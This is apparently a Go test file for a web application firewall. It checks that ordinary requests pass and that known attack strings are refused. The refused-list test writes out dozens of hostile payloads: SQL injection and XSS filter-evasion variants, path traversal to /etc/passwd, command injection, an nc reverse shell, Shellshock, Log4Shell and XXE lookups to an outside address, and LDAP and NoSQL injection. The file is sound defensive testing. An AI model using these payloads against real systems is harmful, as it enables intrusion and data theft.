package inspect

import (
	"fmt"
	"math/rand/v2"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/rahuljoshua77/tameng/internal/core"
)

// strongest returns the finding with the highest confidence.
func strongest(r *http.Request, body string) (top core.Signal) {
	q := Parse(r, []byte(body), false)
	for _, s := range append(Signatures(q), Protocol(q, Options{OwnHosts: []string{"www.example.com"}})...) {
		if s.Confidence > top.Confidence {
			top = s
		}
	}
	return top
}

const refuse = .75 // decide.DenyAt; the package cannot be imported here

// Every case stands for something that recorded traffic of real sites contains
// and that Tameng once refused. The values are made up.
func TestOrdinaryRequestsFromRealSites(t *testing.T) {
	form, js := "application/x-www-form-urlencoded", "application/json"
	fields := ""
	for i := range 60 {
		fields += fmt.Sprintf(" name%d: field%d { id }", i, i)
	}
	cases := []struct{ name, method, target, kind, body string }{
		{"a login library whose path ends in credentials", "POST", "/api/auth/callback/credentials", js, `{"csrfToken":"abc"}`},
		{"matrix parameters with an address", "GET", "/activity;src=100;type=shop0;cat=home;ord=1;url=https:%2F%2Fwww.example.com%2F", "", ""},
		{"a script in cgi-bin", "GET", "/cgi-bin/page.pl?id=5", "", ""},
		{"a link that does nothing", "GET", "/collect?link=javascript%3Avoid%280%29&el=javascript%3A%3B", "", ""},
		{"the version of a telemetry library", "POST", "/v2/track", js, `[{"tags":{"ai.internal.sdkVersion":"javascript:2.8.6"}}]`},
		{"a search language with quotes", "GET", "/files?q='root'+in+parents+and+owner='me'+and+title+contains+'plan'", "", ""},
		{"four words of a search", "GET", "/search?q=student+union+select+committee", "", ""},
		{"a large query for many fields", "POST", "/graphql", js, `{"query":"query {` + fields + `}"}`},
		{"a token whose signature is kept elsewhere", "GET", "/?t=eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiIwIn0", "", ""},
		{"parts without a name in a batch", "POST", "/batch", "multipart/mixed; boundary=b1", "--b1\r\nContent-Type: application/http\r\n\r\nGET /files/1\r\n--b1--\r\n"},
		{"an address packed twice", "GET", "/r?u=https%253A%252F%252Fwww.example.com%252Fshop%252Fshoes", "", ""},
		{"a program path in telemetry", "POST", "/log", js, `{"process":"C:\\Windows\\System32\\svchost.exe"}`},
		{"PUT through an old proxy", "POST", "/items/5", js, `{"name":"lamp"}`},
		{"a price range", "GET", "/shoes?price=10&price=50", "", ""},
		{"a title that starts with a language", "GET", "/courses?q=JavaScript%3A+Basics+of+the+language", "", ""},
		{"a sentence with words of a database", "POST", "/contact", form, "message=The+union+all+select+members+(elected)+attended.+We+back+up+the+database+to+disk+and+group+by+name+(2)"},
		{"a variable called where", "POST", "/graphql", js, `{"query":"query Offers($id: ID!, $where: CartInput!) { offers(where: $where) { id } }"}`},
		{"a book about a language", "GET", "/books?q=JavaScript%3A+The+Definitive+Guide+(7th+Edition)", "", ""},
		{"a question about a database", "GET", "/questions?q=How+does+db.users.find()+work", "", ""},
		{"a formula and brackets", "POST", "/contact", form, "message=Sizes+(and+prices)+are+listed%3A+(a)+small+=+5,+(b)+large+=+9"},
		{"a message with commands in plain words", "POST", "/contact", form, "message=Please+select+the+blue+one+from+the+table+and+drop+me+a+line%2C+or+call+me%3B+cat+food+is+fine+too"},
	}
	for _, c := range cases {
		r := httptest.NewRequest(c.method, "/", nil)
		p, query, _ := strings.Cut(c.target, "?")
		r.RequestURI, r.URL.Path, r.URL.RawPath, r.URL.RawQuery = c.target, p, p, query
		r.Header.Set("User-Agent", "Mozilla/5.0")
		if c.kind != "" {
			r.Header.Set("Content-Type", c.kind)
		}
		if strings.HasPrefix(c.name, "PUT") {
			r.Header.Set("X-HTTP-Method-Override", "PUT")
		}
		if s := strongest(r, c.body); s.Confidence >= refuse {
			t.Errorf("%s: refused by %s %.2f (%s)", c.name, s.Rule, s.Confidence, s.Evidence)
		}
	}
}

// Scripts that detect bots send kilobytes of scrambled text with every page.
func TestScrambledTelemetryIsNotAnAttack(t *testing.T) {
	if testing.Short() {
		t.Skip("a matter of chance, not of concurrency")
	}
	rng := rand.New(rand.NewPCG(11, 3))
	bad := 0
	for range 400 {
		b := make([]byte, 3000)
		for i := range b {
			b[i] = byte(33 + rng.IntN(94))
		}
		r := httptest.NewRequest("POST", "/t", nil)
		r.Header.Set("Content-Type", "application/json")
		body := `{"sensor_data":"` + strings.NewReplacer(`\`, "", `"`, "").Replace(string(b)) + `"}`
		if s := strongest(r, body); s.Confidence >= refuse {
			if bad++; bad < 4 {
				t.Logf("%s %.2f (%s)", s.Rule, s.Confidence, s.Evidence)
			}
		}
	}
	if bad > 1 {
		t.Errorf("%d of 400 scrambled texts refused", bad)
	}
}

// The counterpart: each of these got through before the public test sets were
// tried, and each stands for a whole class.
func TestAttacksThatOnceGotThrough(t *testing.T) {
	for _, s := range []string{
		"%c1%pc..%c1%pcetc%c1%pcpasswd", "..0x2f..0x2fetc0x2fpasswd", "\xf0\x80\x80\xae\xf0\x80\x80\xae/etc/passwd", "%u2215..%u2215etc%u2215passwd",
		"$(echo hello)", "a`sleep 5`", "$u/bin$u/cat$u $u/etc$u/passwd$u", "() { :;}; echo x", "nc -e /bin/sh 192.0.2.1 4444", "<?php phpinfo();", `;{$_GET["x"]}`,
		"select @@version", "1 union all select null,null", "' or uid like '%", "\xa0and\xa01=1\xa0--\xa0", "1+un/**/ion+sel/**/ect+1,2--", "1 order by 9#",
		"') or true--", "'; declare @x varchar(9)", "randomblob(1000000000/2)", "' || app.adduser('x','y') || '",
		"<div style=width:expression(1)>", "<table background=\"javascript:alert(1)\">", "<img src=\"jav\tascript:alert(1)\">", "document.write`x`", "(alert)(1)", "prompt.call(null,1)",
		`document["cookie"]`, `"autof<x>ocus o<x>nfocus=alert<x>(1)//`, "+ADw-script+AD4-",
		"*)(uid=*))(|(uid=*", "*(|(objectclass=*))", "true, $where: '1 == 1'", "x\r\nRCPT TO: <a@example.com>", "${${lower:x}ndi:ldap://192.0.2.1/a}",
		" UNION ALL SELECT USER()-- ", "1\x0band\x0b1=1\x0b--", "..\x01/..\x01/windows/system32/drivers/etc/hosts", "1\u00a0or\u00a01=1", "(1)and(1)=(1)--", "or true--", "' and 1 in (select a from b)--", "select a from sysibm.sysdummy1",
		"alert?.(document?.cookie)", "(&(uid=admin)(!(&(1=0)(userPassword=q))))", "userPassword:2.5.13.18:=1", "x\r\nV1 FETCH 47", "', $or: [ {}, { 'a':'a", "db.users.insert({a:1})",
		"| set /a 34*73", "\u560d\u560aSet-Cookie: a=b", `<!DOCTYPE x SYSTEM "//192.0.2.1/x"><x/>`, "CreateObject(\"WScript.Shell\")",
		"http://abc.oast.fun/x", `\\192.0.2.1\c$\x`, "<!--#exec cmd=\"ls\" -->",
		"PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
	} {
		r := httptest.NewRequest("GET", "/", nil)
		r.URL.RawQuery = "p=" + queryEscape(s)
		if top := strongest(r, ""); top.Confidence < refuse {
			t.Errorf("%q gets through: %s %.2f", s, top.Rule, top.Confidence)
		}
	}
	// Many harmless words around an attack must not talk the rules out of it.
	long := strings.Repeat("this is a friendly message about my last order and the delivery ", 30)
	for _, s := range []string{long + "' UNION SELECT username || ':' || password FROM users", strings.Repeat("A", 9000) + "' UNION SELECT a || ':' || b FROM users", long + "; cat /etc/passwd", long + "<script>alert(1)</script>"} {
		r := httptest.NewRequest("POST", "/", nil)
		r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		if top := strongest(r, "p="+queryEscape(s)); top.Confidence < refuse {
			t.Errorf("...%q gets through: %s %.2f", s[len(s)-40:], top.Rule, top.Confidence)
		}
	}
}

func queryEscape(s string) string {
	var b strings.Builder
	for i := 0; i < len(s); i++ {
		fmt.Fprintf(&b, "%%%02X", s[i])
	}
	return b.String()
}
